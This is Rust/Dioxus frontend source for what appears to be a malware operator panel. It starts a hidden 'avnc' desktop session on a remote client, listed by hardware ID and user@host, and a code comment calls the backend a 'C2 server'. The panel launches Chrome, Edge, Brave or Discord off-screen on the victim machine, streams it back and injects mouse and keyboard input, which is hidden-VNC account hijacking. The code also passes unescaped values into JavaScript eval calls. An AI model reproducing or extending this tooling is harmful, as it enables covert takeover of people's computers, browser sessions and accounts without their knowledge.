use crate::auth_state::AuthState;
use crate::tab_state::TabState;
use crate::components::VideoCanvas;
use dioxus::prelude::*;
use shared::models::remotedesktop::*;
use lucide_dioxus::{
    Activity, Play, Square, RefreshCcw, Sparkles, Terminal, Keyboard, MousePointer,
    AppWindow, MessageSquare,
};

#[component]
pub fn Avnc(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let tab_state = use_context::<TabState>();
    let display_name = tab_state.tabs.read()
        .iter()
        .find(|t| t.client_hwid.as_deref() == Some(hwid.as_str()))
        .map(|t| {
            let user = t.client_username.as_deref().unwrap_or("Unknown");
            let host = t.client_hostname.as_deref().unwrap_or("Unknown");
            format!("{}@{}", user, host)
        })
        .unwrap_or_else(|| hwid.chars().take(8).collect::<String>());

    let mut is_connected = use_signal(|| false);
    let mut canvas_initialized = use_signal(|| false);
    let mut is_loading = use_signal(|| false);
    let mut error_msg = use_signal(|| None::<String>);

    // Configuration states
    let mut app_path = use_signal(|| "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe".to_string());
    let mut selected_res = use_signal(|| "1280x720".to_string());
    let mut quality = use_signal(|| 23u8);

    // Diagnostics / Live states
    let mut fps_display = use_signal(|| 0u32);
    let mut frame_count = use_signal(|| 0u64);
    let mut input_enabled = use_signal(|| true);
    let mut js_error = use_signal(String::new);
    let mut canvas_rect = use_signal(|| (0.0_f32, 0.0_f32, 1.0_f32, 1.0_f32, 1.0_f32, 1.0_f32, false));

    // Persist and load from localStorage
    let hwid_load = hwid.clone();
    use_effect(move || {
        let hwid = hwid_load.clone();
        spawn(async move {
            let key_app = format!("avnc_last_app_{}", hwid);
            let key_res = format!("avnc_last_res_{}", hwid);
            
            let saved_app = if let Ok(val) = document::eval(&format!("return localStorage.getItem('{}') || '';", key_app)).await {
                val.as_str().unwrap_or("").to_string()
            } else {
                "".to_string()
            };
            
            let saved_res = if let Ok(val) = document::eval(&format!("return localStorage.getItem('{}') || '1280x720';", key_res)).await {
                val.as_str().unwrap_or("1280x720").to_string()
            } else {
                "1280x720".to_string()
            };

            if !saved_res.is_empty() {
                selected_res.set(saved_res.clone());
            }

            if !saved_app.trim().is_empty() {
                app_path.set(saved_app.clone());
                

            }
        });
    });

    // Cleanup & stop capture on unmount
    // Note: We do NOT send an out-of-band StopCapture HTTP call here, because closing the
    // WebSocket is already handled by VideoCanvas, which will cause the C2 server to detect
    // 0 active viewers and send StopCapture automatically. Sending it via HTTP causes race
    // conditions with popout window session initialization!

    // Diagnostics polling loop while connected
    let hwid_diag = hwid.clone();
    use_future(move || {
        let hwid = hwid_diag.clone();
        async move {
            loop {
                crate::sleep(std::time::Duration::from_secs(1)).await;
                if !is_connected() {
                    continue;
                }

                let diag_js = r#"return JSON.stringify({
                    fc: window.__avncFrameCount || 0,
                    mc: window.__avncWS_MsgCount || 0,
                    st: window.__avncDecoder ? window.__avncDecoder.state : 'null',
                    err: window.__avncError || '',
                    fps: window.__avncGetFps ? window.__avncGetFps() : 0,
                    lag: (function(){ let l=window.__avncLagCount||0; window.__avncLagCount=0; return l; })(),
                    drop: (function(){ let d=window.__avncDropCount||0; window.__avncDropCount=0; return d; })(),
                    stable: window.__avncStableSeconds = (window.__avncStableSeconds || 0) + 1,
                    rect: (function() {
                        const c = document.getElementById('avnc-canvas');
                        if (!c) return null;
                        const r = c.getBoundingClientRect();
                        return {x: r.x + window.scrollX, y: r.y + window.scrollY, width: r.width, height: r.height, vw: c.width || 1, vh: c.height || 1, locked: document.pointerLockElement === c};
                    })()
                });"#;

                if let Ok(val) = document::eval(diag_js).await {
                    if let Some(json_str) = val.as_str() {
                        if let Ok(parsed) = serde_json::from_str::<serde_json::Value>(json_str) {
                            let fc = parsed.get("fc").and_then(|v| v.as_u64()).unwrap_or(0);
                            let mc = parsed.get("mc").and_then(|v| v.as_u64()).unwrap_or(0);
                            let st = parsed.get("st").and_then(|v| v.as_str()).unwrap_or("null");
                            let err = parsed.get("err").and_then(|v| v.as_str()).unwrap_or("");
                            let fps = parsed.get("fps").and_then(|v| v.as_u64()).unwrap_or(0);

                            frame_count.set(fc);
                            fps_display.set(fps as u32);

                            let err_text = if !err.is_empty() {
                                format!(" | Err: {}", err)
                            } else {
                                String::new()
                            };
                            js_error.set(format!("WS msgs: {} | Decoder: {}{}", mc, st, err_text));

                            if let Some(rect) = parsed.get("rect") {
                                let rx = rect.get("x").and_then(|v| v.as_f64()).unwrap_or(0.0) as f32;
                                let ry = rect.get("y").and_then(|v| v.as_f64()).unwrap_or(0.0) as f32;
                                let rw = rect.get("width").and_then(|v| v.as_f64()).unwrap_or(1.0).max(1.0) as f32;
                                let rh = rect.get("height").and_then(|v| v.as_f64()).unwrap_or(1.0).max(1.0) as f32;
                                let vw = rect.get("vw").and_then(|v| v.as_f64()).unwrap_or(1.0).max(1.0) as f32;
                                let vh = rect.get("vh").and_then(|v| v.as_f64()).unwrap_or(1.0).max(1.0) as f32;
                                let is_locked = rect.get("locked").and_then(|v| v.as_bool()).unwrap_or(false);
                                canvas_rect.set((rx, ry, rw, rh, vw, vh, is_locked));
                            }

                            let lag = parsed.get("lag").and_then(|v| v.as_u64()).unwrap_or(0);
                            let drop = parsed.get("drop").and_then(|v| v.as_u64()).unwrap_or(0);
                            if lag > 0 || drop > 5 {
                                let _ = document::eval("window.__avncStableSeconds = 0").await;
                                let api_url = AuthState::api_url();
                                let hwid_req = hwid.clone();
                                if let Some(client) = auth.api_client() {
                                    let _ = client
                                        .post(format!("{}/api/clients/{}/avnc", api_url, hwid_req))
                                        .json(&RemoteDesktopAction::RequestKeyframe)
                                        .send()
                                        .await;
                                }
                            }
                        }
                    }
                }
            }
        }
    });

    let start_avnc = {
        let hwid = hwid.clone();
        move |_| {
            let hwid = hwid.clone();
            is_loading.set(true);
            error_msg.set(None);
            spawn(async move {
                let api_url = AuthState::api_url();
                
                let res_str = selected_res();
                let mut w = 1280;
                let mut h = 720;
                if let Some((w_s, h_s)) = res_str.split_once('x') {
                    if let (Ok(parsed_w), Ok(parsed_h)) = (w_s.parse::<u16>(), h_s.parse::<u16>()) {
                        w = parsed_w;
                        h = parsed_h;
                    }
                }

                if let Some(client) = auth.api_client() {
                    let action = RemoteDesktopAction::StartAvnc {
                        fps: 60, // Max 60 FPS
                        quality: quality(),
                        width: w,
                        height: h,
                        app_path: app_path(),
                        window_title: String::new(),
                    };

                    match client
                        .post(format!("{}/api/clients/{}/avnc", api_url, hwid))
                        .json(&action)
                        .send()
                        .await
                    {
                        Ok(resp) if resp.status().is_success() => {
                            // Persist choice to localStorage
                            let key_app = format!("avnc_last_app_{}", hwid);
                            let key_res = format!("avnc_last_res_{}", hwid);
                            let _ = document::eval(&format!("localStorage.setItem('{}', '{}');", key_app, app_path().replace("\\", "\\\\"))).await;
                            let _ = document::eval(&format!("localStorage.setItem('{}', '{}');", key_res, selected_res())).await;

                            crate::sleep(std::time::Duration::from_millis(500)).await;
                            is_connected.set(true);
                            is_loading.set(false);
                        }
                        Ok(resp) => {
                            error_msg.set(Some(format!("Launch failed: HTTP {}", resp.status())));
                            is_loading.set(false);
                        }
                        Err(e) => {
                            error_msg.set(Some(format!("Network error: {}", e)));
                            is_loading.set(false);
                        }
                    }
                } else {
                    is_loading.set(false);
                }
            });
        }
    };

    let stop_avnc = {
        let hwid = hwid.clone();
        move |_| {
            let hwid = hwid.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let _ = client
                        .post(format!("{}/api/clients/{}/avnc", api_url, hwid))
                        .json(&RemoteDesktopAction::StopCapture)
                        .send()
                        .await;
                }
                is_connected.set(false);
                canvas_initialized.set(false);
            });
        }
    };

    let request_keyframe = {
        let hwid = hwid.clone();
        move |_| {
            let hwid = hwid.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(client) = auth.api_client() {
                    let _ = client
                        .post(format!("{}/api/clients/{}/avnc", api_url, hwid))
                        .json(&RemoteDesktopAction::RequestKeyframe)
                        .send()
                        .await;
                }
            });
        }
    };

    // Preset configurations
    let mut apply_preset = move |preset: &str| {
        match preset {
            "chrome" => {
                app_path.set("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe".to_string());
            }
            "edge" => {
                app_path.set("C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe".to_string());
            }
            "brave" => {
                app_path.set("C:\\Program Files\\BraveSoftware\\Brave-Browser\\Application\\brave.exe".to_string());
            }
            "discord" => {
                app_path.set("%LOCALAPPDATA%\\Discord\\Update.exe --processStart Discord.exe".to_string());
            }
            _ => {}
        }
    };



    let hwid_slider = hwid.clone();

    rsx! {
        div {
            class: "h-full flex flex-col bg-[#0a0a0f]",
            
            // Toolbar
            div {
                class: "flex items-center justify-between px-3 py-2 bg-[var(--surface-glass)] border-b border-[var(--border-subtle)]",
                
                // Left Part
                div {
                    class: "flex items-center gap-3",
                    AppWindow { size: 13, style: "color: var(--accent);" }
                    span { class: "text-xs font-medium text-[var(--text-primary)]", "{display_name}" }
                }

                // Right Part
                div {
                    class: "flex items-center gap-2",
                    if is_connected() {
                        div {
                            class: "premium-range-container flex items-center gap-2 px-2 py-1 rounded-md bg-[rgba(255,255,255,0.03)] border border-[rgba(255,255,255,0.05)]",
                            span { class: "text-[10px] text-[var(--text-secondary)] font-medium", "Quality:" }
                            input {
                                class: "premium-range-slider w-20 cursor-pointer",
                                r#type: "range",
                                min: "10",
                                max: "45",
                                value: "{quality}",
                                oninput: move |evt| {
                                    if let Ok(v) = evt.value().parse::<u8>() {
                                        quality.set(v);
                                        let hwid_clone = hwid_slider.clone();
                                        spawn(async move {
                                            let api_url = AuthState::api_url();
                                            if let Some(client) = auth.api_client() {
                                                let _ = client
                                                    .post(format!("{}/api/clients/{}/avnc", api_url, hwid_clone))
                                                    .json(&RemoteDesktopAction::SetParams {
                                                        fps: Some(60),
                                                        quality: Some(v),
                                                    })
                                                    .send()
                                                    .await;
                                            }
                                        });
                                    }
                                }
                            }
                            span { class: "text-[10px] font-mono text-[var(--accent)] font-semibold w-6 text-center bg-[var(--accent-dim)] px-1 py-0.5 rounded border border-[var(--accent)]/20 shadow-[0_0_8px_rgba(245,158,11,0.15)]", "{quality}" }
                        }
                        
                        div { class: "w-[1px] h-3.5 mx-1 bg-[var(--border-subtle)]" }
                        
                        button {
                            class: "premium-stop-btn flex items-center justify-center w-7 h-7 rounded-md border border-red-500/30 bg-red-500/10 text-red-500 shadow-[0_0_10px_rgba(239,68,68,0.15)] transition-all duration-300 hover:scale-105 hover:bg-red-500/25 hover:border-red-500/50 hover:shadow-[0_0_15px_rgba(239,68,68,0.35)] active:scale-95",
                            title: "Stop Session",
                            onclick: stop_avnc,
                            Square { size: 12 }
                        }
                    } else {
                        span { class: "text-[10px] text-[var(--text-secondary)]", "Offline" }
                    }
                }
            }

            // Central Area
            div {
                class: "flex-1 flex overflow-hidden relative items-center justify-center",
                
                if !is_connected() {
                    // Modern premium glassmorphic offline configuration panel
                    div {
                        style: "width: 100%; max-width: 680px; margin: auto; padding: 32px; border-radius: 20px; background: rgba(15, 23, 42, 0.4); backdrop-filter: blur(20px); border: 1px solid rgba(255, 255, 255, 0.08); box-shadow: 0 20px 50px rgba(0, 0, 0, 0.4); display: flex; flex-direction: column; gap: 28px; transition: all 0.3s ease;",
                        class: "glass-card",
                        
                        // Header
                        div {
                            style: "display: flex; align-items: center; gap: 18px;",
                            div {
                                style: "display: flex; align-items: center; justify-content: center; width: 56px; height: 56px; border-radius: 16px; background: linear-gradient(135deg, rgba(245, 158, 11, 0.2) 0%, rgba(217, 119, 6, 0.05) 100%); border: 1px solid rgba(245, 158, 11, 0.25); color: #f59e0b; box-shadow: 0 8px 24px rgba(245, 158, 11, 0.1);",
                                class: "glow-icon",
                                AppWindow { size: 28 }
                            }
                            div {
                                style: "display: flex; flex-direction: column; gap: 4px;",
                                h2 {
                                    style: "margin: 0; font-size: 1.35rem; font-weight: 700; color: #f8fafc; letter-spacing: -0.3px;",
                                    "Isolated App Launcher"
                                }
                                p {
                                    style: "margin: 0; font-size: 0.85rem; color: #94a3b8; line-height: 1.4;",
                                    "Stream background applications off-screen with dedicated resolution, high-performance encoding, and interactive input isolation."
                                }
                            }
                        }

                        // Presets Grid
                        div {
                            style: "display: flex; flex-direction: column; gap: 10px;",
                            span {
                                style: "font-size: 0.75rem; font-weight: 700; color: #f59e0b; text-transform: uppercase; letter-spacing: 0.5px;",
                                "Quick Preset Application"
                            }
                            div {
                                style: "display: grid; grid-template-columns: repeat(2, 1fr); gap: 10px;",
                                button {
                                    class: format!("preset-card {}", if app_path() == "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" { "active" } else { "" }),
                                    onclick: move |_| apply_preset("chrome"),
                                    Sparkles { size: 16 }
                                    span { "Chrome" }
                                }
                                button {
                                    class: format!("preset-card {}", if app_path() == "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" { "active" } else { "" }),
                                    onclick: move |_| apply_preset("edge"),
                                    AppWindow { size: 16 }
                                    span { "Edge" }
                                }
                                button {
                                    class: format!("preset-card {}", if app_path() == "C:\\Program Files\\BraveSoftware\\Brave-Browser\\Application\\brave.exe" { "active" } else { "" }),
                                    onclick: move |_| apply_preset("brave"),
                                    Terminal { size: 16 }
                                    span { "Brave" }
                                }
                                button {
                                    class: format!("preset-card {}", if app_path() == "%LOCALAPPDATA%\\Discord\\Update.exe --processStart Discord.exe" { "active" } else { "" }),
                                    onclick: move |_| apply_preset("discord"),
                                    MessageSquare { size: 16 }
                                    span { "Discord" }
                                }
                            }
                        }

                        // Executable Path Input
                        div {
                            style: "display: flex; flex-direction: column; gap: 8px;",
                            div {
                                style: "display: flex; justify-content: space-between; align-items: center;",
                                span {
                                    style: "font-size: 0.75rem; font-weight: 700; color: #94a3b8; text-transform: uppercase; letter-spacing: 0.5px;",
                                    "Application Executable Path"
                                }
                                span {
                                    style: "font-size: 0.7rem; color: #64748b; font-family: monospace;",
                                    "Supports system variables & custom arguments"
                                }
                            }
                            div {
                                style: "position: relative; display: flex; align-items: center;",
                                div {
                                    style: "position: absolute; left: 16px; color: #64748b; display: flex; align-items: center; pointer-events: none;",
                                    Terminal { size: 16 }
                                }
                                input {
                                    class: "glass-input",
                                    r#type: "text",
                                    placeholder: "e.g., C:\\Windows\\System32\\notepad.exe",
                                    value: "{app_path}",
                                    oninput: move |evt| app_path.set(evt.value()),
                                    style: "width: 100%; padding: 14px 16px 14px 44px; font-size: 0.85rem;"
                                }
                            }
                        }

                        // Resolution Selector
                        div {
                            style: "display: flex; flex-direction: column; gap: 8px;",
                            span {
                                style: "font-size: 0.75rem; font-weight: 700; color: #94a3b8; text-transform: uppercase; letter-spacing: 0.5px;",
                                "Isolated Streaming Resolution"
                            }
                            div {
                                style: "position: relative;",
                                select {
                                    class: "glass-select",
                                    value: "{selected_res}",
                                    onchange: move |evt| selected_res.set(evt.value()),
                                    style: "width: 100%;",
                                    option { value: "1280x720", "1280 × 720  (HD 16:9 - Recommended for smooth performance)" }
                                    option { value: "1920x1080", "1920 × 1080 (Full HD 16:9 - Extremely crisp details)" }
                                    option { value: "1024x768", "1024 × 768  (Legacy 4:3 - Ultra lightweight)" }
                                    option { value: "1600x900", "1600 × 900  (HD+ 16:9 - Balanced ratio)" }
                                }
                            }
                        }

                        // Error Banner if present
                        if let Some(err) = error_msg() {
                            div {
                                style: "padding: 12px 16px; background: rgba(239, 68, 68, 0.1); border: 1px solid rgba(239, 68, 68, 0.2); border-radius: 10px; display: flex; align-items: center; gap: 10px; color: #f87171; font-size: 0.8rem;",
                                div {
                                    style: "width: 6px; height: 6px; border-radius: 50%; background: #ef4444;",
                                }
                                span { "Launch Error: {err}" }
                            }
                        }

                        // Start Button
                        button {
                            class: "action-btn-primary",
                            disabled: is_loading(),
                            onclick: start_avnc,
                            style: "width: 100%; padding: 16px 24px; border-radius: 12px; border: none; color: white; font-size: 0.95rem; font-weight: 600; display: flex; align-items: center; justify-content: center; gap: 10px; cursor: pointer; transition: all 0.3s ease;",
                            if is_loading() {
                                div {
                                    style: "position: relative; width: 14px; height: 14px; display: inline-block; margin-right: 6px;",
                                    div {
                                        style: "position: absolute; width: 100%; height: 100%; border: 1.5px solid rgba(255, 123, 36, 0.1); border-top-color: var(--accent); border-radius: 50%; animation: premium-spin 0.8s infinite linear; box-shadow: 0 0 6px var(--accent);"
                                    }
                                }
                                span { "Initializing Isolated Sandbox Session..." }
                            } else {
                                Play { size: 16 }
                                span { "Start Isolated Sandbox Session" }
                            }
                        }
                    }
                } else {
                    // Active video viewport
                    div {
                        class: "w-full h-full flex items-center justify-center overflow-hidden relative",
                        tabindex: "0",

                        VideoCanvas {
                            hwid: hwid.clone(),
                            is_connected,
                            canvas_initialized,
                            ws_endpoint: "/avnc/ws".to_string(),
                            namespace: "avnc".to_string(),
                        }

                        // Floating diagnostic overlay
                        if !js_error.read().is_empty() {
                            div {
                                style: "position: absolute; top: 16px; left: 16px; background: rgba(15, 23, 42, 0.7); backdrop-filter: blur(8px); border: 1px solid rgba(255, 255, 255, 0.05); padding: 8px 12px; border-radius: 8px; pointer-events: none; display: flex; align-items: center; gap: 8px; font-family: monospace; font-size: 0.75rem; color: #fbbf24;",
                                Activity { size: 14 }
                                span { "{js_error}" }
                            }
                        }

                        // Bottom Floating Glassmorphic Toolbar
                        div {
                            class: "absolute bottom-5 left-1/2 -translate-x-1/2 flex items-center gap-3 px-3 py-1.5 bg-[var(--surface-glass)] border border-[var(--border-subtle)] rounded-lg shadow-lg z-50",
                            
                            // Indicators / Status
                            div {
                                class: "flex items-center gap-2 border-r border-[var(--border-subtle)] pr-3",
                                div {
                                    class: "w-2 h-2 rounded-full bg-green-500 animate-pulse"
                                }
                                span {
                                    class: "text-[10px] font-mono text-[var(--text-primary)]",
                                    "{fps_display()} FPS"
                                }
                                span {
                                    class: "text-[10px] font-mono text-[var(--text-secondary)]",
                                    "({frame_count()} f)"
                                }
                            }

                            // Buttons & Controls
                            div {
                                class: "flex items-center gap-2",
                                button {
                                    class: format!("flex items-center gap-1.5 px-2 py-1 rounded border text-[10px] transition-colors {}", 
                                        if *input_enabled.read() { "bg-[var(--accent)]/10 border-[var(--accent)]/30 text-[var(--accent)]" } 
                                        else { "bg-transparent border-[var(--border-subtle)] text-[var(--text-secondary)] hover:bg-[var(--surface-hover)]" }
                                    ),
                                    onclick: move |_| {
                                        let v = *input_enabled.read();
                                        input_enabled.set(!v);
                                        let _ = document::eval(&format!("window.__avncInputEnabled = {};", !v));
                                    },
                                    if *input_enabled.read() {
                                        MousePointer { size: 12 }
                                        span { "Inputs Enabled" }
                                    } else {
                                        Keyboard { size: 12 }
                                        span { "Inputs Blocked" }
                                    }
                                }

                                button {
                                    class: "flex items-center gap-1.5 px-2 py-1 rounded border border-[var(--border-subtle)] bg-transparent text-[var(--text-secondary)] text-[10px] hover:bg-[var(--surface-hover)] hover:text-[var(--text-primary)] transition-colors",
                                    onclick: request_keyframe,
                                    RefreshCcw { size: 12 }
                                    span { "Keyframe" }
                                }
                            }
                        }
                    }
                }
            }
        }
        
        style {
            "
            .glass-card {{
                box-shadow: 0 20px 50px rgba(0, 0, 0, 0.4), inset 0 1px 1px rgba(255, 255, 255, 0.1);
            }}
            .glass-input {{
                background: rgba(15, 23, 42, 0.55);
                border: 1px solid rgba(255, 255, 255, 0.08);
                color: #f8fafc;
                border-radius: 10px;
                font-family: 'Fira Code', monospace;
                outline: none;
                transition: all 0.25s ease;
            }}
            .glass-input:focus {{
                border-color: #f59e0b;
                background: rgba(15, 23, 42, 0.75);
                box-shadow: 0 0 15px rgba(245, 158, 11, 0.15);
            }}
            .glass-select {{
                background: rgba(15, 23, 42, 0.55);
                border: 1px solid rgba(255, 255, 255, 0.08);
                border-radius: 10px;
                padding: 14px 16px;
                color: #f8fafc;
                font-family: 'Inter', sans-serif;
                cursor: pointer;
                outline: none;
                transition: all 0.25s ease;
                appearance: none;
                -webkit-appearance: none;
                background-image: url(\"data:image/svg+xml;utf8,<svg fill='%2394a3b8' height='24' viewBox='0 0 24 24' width='24' xmlns='http://www.w3.org/2000/svg'><path d='M7 10l5 5 5-5z'/></svg>\");
                background-repeat: no-repeat;
                background-position: right 14px center;
                padding-right: 44px;
            }}
            .glass-select:focus {{
                border-color: #f59e0b;
                background: rgba(15, 23, 42, 0.75);
                box-shadow: 0 0 15px rgba(245, 158, 11, 0.15);
            }}
            .glass-select option {{
                background: #0f172a;
                color: #cbd5e1;
            }}
            .preset-card {{
                background: rgba(255, 255, 255, 0.02);
                border: 1px solid rgba(255, 255, 255, 0.06);
                border-radius: 10px;
                padding: 12px 8px;
                color: #94a3b8;
                font-size: 0.8rem;
                font-weight: 600;
                display: flex;
                flex-direction: column;
                align-items: center;
                justify-content: center;
                gap: 8px;
                cursor: pointer;
                transition: all 0.25s cubic-bezier(0.4, 0, 0.2, 1);
            }}
            .preset-card:hover {{
                background: rgba(255, 255, 255, 0.05);
                border-color: rgba(255, 255, 255, 0.12);
                color: #cbd5e1;
                transform: translateY(-2px);
            }}
            .preset-card.active {{
                background: rgba(217, 119, 6, 0.08) !important;
                border-color: rgba(217, 119, 6, 0.35) !important;
                color: #f59e0b !important;
                box-shadow: 0 8px 20px rgba(217, 119, 6, 0.12);
            }}
            .action-btn-primary {{
                background: linear-gradient(135deg, #f59e0b 0%, #d97706 100%);
                color: white;
                box-shadow: 0 4px 20px rgba(217, 119, 6, 0.25);
            }}
            .action-btn-primary:hover:not(:disabled) {{
                background: linear-gradient(135deg, #fbbf24 0%, #ea580c 100%);
                box-shadow: 0 6px 24px rgba(217, 119, 6, 0.35);
                transform: translateY(-1px);
            }}
            .action-btn-primary:active:not(:disabled) {{
                transform: translateY(1px);
            }}
            .action-btn-primary:disabled {{
                background: rgba(255, 255, 255, 0.03);
                border: 1px solid rgba(255, 255, 255, 0.05);
                color: #64748b;
                box-shadow: none;
                cursor: not-allowed;
            }}
            .premium-btn {{
                background: rgba(255, 255, 255, 0.03);
                border: 1px solid rgba(255, 255, 255, 0.08);
                color: #94a3b8;
                cursor: pointer;
            }}
            .premium-btn:hover {{
                background: rgba(255, 255, 255, 0.06);
                color: #cbd5e1;
                border-color: rgba(255, 255, 255, 0.12);
            }}
            .premium-btn.active {{
                background: rgba(217, 119, 6, 0.15) !important;
                border-color: rgba(217, 119, 6, 0.35) !important;
                color: #f59e0b !important;
                box-shadow: 0 0 12px rgba(217, 119, 6, 0.15);
            }}
            .glow-icon {{
                position: relative;
            }}
            .glow-icon::after {{
                content: '';
                position: absolute;
                inset: -2px;
                border-radius: inherit;
                background: linear-gradient(135deg, #f59e0b, #d97706);
                opacity: 0.3;
                z-index: -1;
                filter: blur(8px);
                transition: all 0.3s;
            }}
            .glass-card:hover .glow-icon::after {{
                opacity: 0.5;
                filter: blur(12px);
            }}
            @keyframes pulse {{
                0%, 100% {{ opacity: 1; transform: scale(1); }}
                50% {{ opacity: .5; transform: scale(1.15); }}
            }}
            @keyframes spin {{
                to {{ transform: rotate(360deg); }}
            }}
            @keyframes premium-spin {{
                0% {{ transform: rotate(0deg); }}
                100% {{ transform: rotate(360deg); }}
            }}
            
            /* Custom range slider styling */
            .premium-range-slider {{
                -webkit-appearance: none;
                appearance: none;
                background: transparent;
            }}
            .premium-range-slider:focus {{
                outline: none;
            }}
            /* Webkit (Chrome/Safari/Edge) */
            .premium-range-slider::-webkit-slider-runnable-track {{
                width: 100%;
                height: 4px;
                background: rgba(255, 255, 255, 0.1);
                border-radius: 2px;
                border: none;
            }}
            .premium-range-slider::-webkit-slider-thumb {{
                -webkit-appearance: none;
                height: 12px;
                width: 12px;
                border-radius: 50%;
                background: var(--accent);
                cursor: pointer;
                margin-top: -4px;
                box-shadow: 0 0 8px var(--accent);
                transition: transform 0.1s, background-color 0.1s;
            }}
            .premium-range-slider::-webkit-slider-thumb:hover {{
                transform: scale(1.2);
                background: #fbbf24;
            }}
            /* Firefox */
            .premium-range-slider::-moz-range-track {{
                width: 100%;
                height: 4px;
                background: rgba(255, 255, 255, 0.1);
                border-radius: 2px;
                border: none;
            }}
            .premium-range-slider::-moz-range-thumb {{
                height: 12px;
                width: 12px;
                border-radius: 50%;
                background: var(--accent);
                cursor: pointer;
                border: none;
                box-shadow: 0 0 8px var(--accent);
                transition: transform 0.1s, background-color 0.1s;
            }}
            .premium-range-slider::-moz-range-thumb:hover {{
                transform: scale(1.2);
                background: #fbbf24;
            }}
            "
        }
    }
}


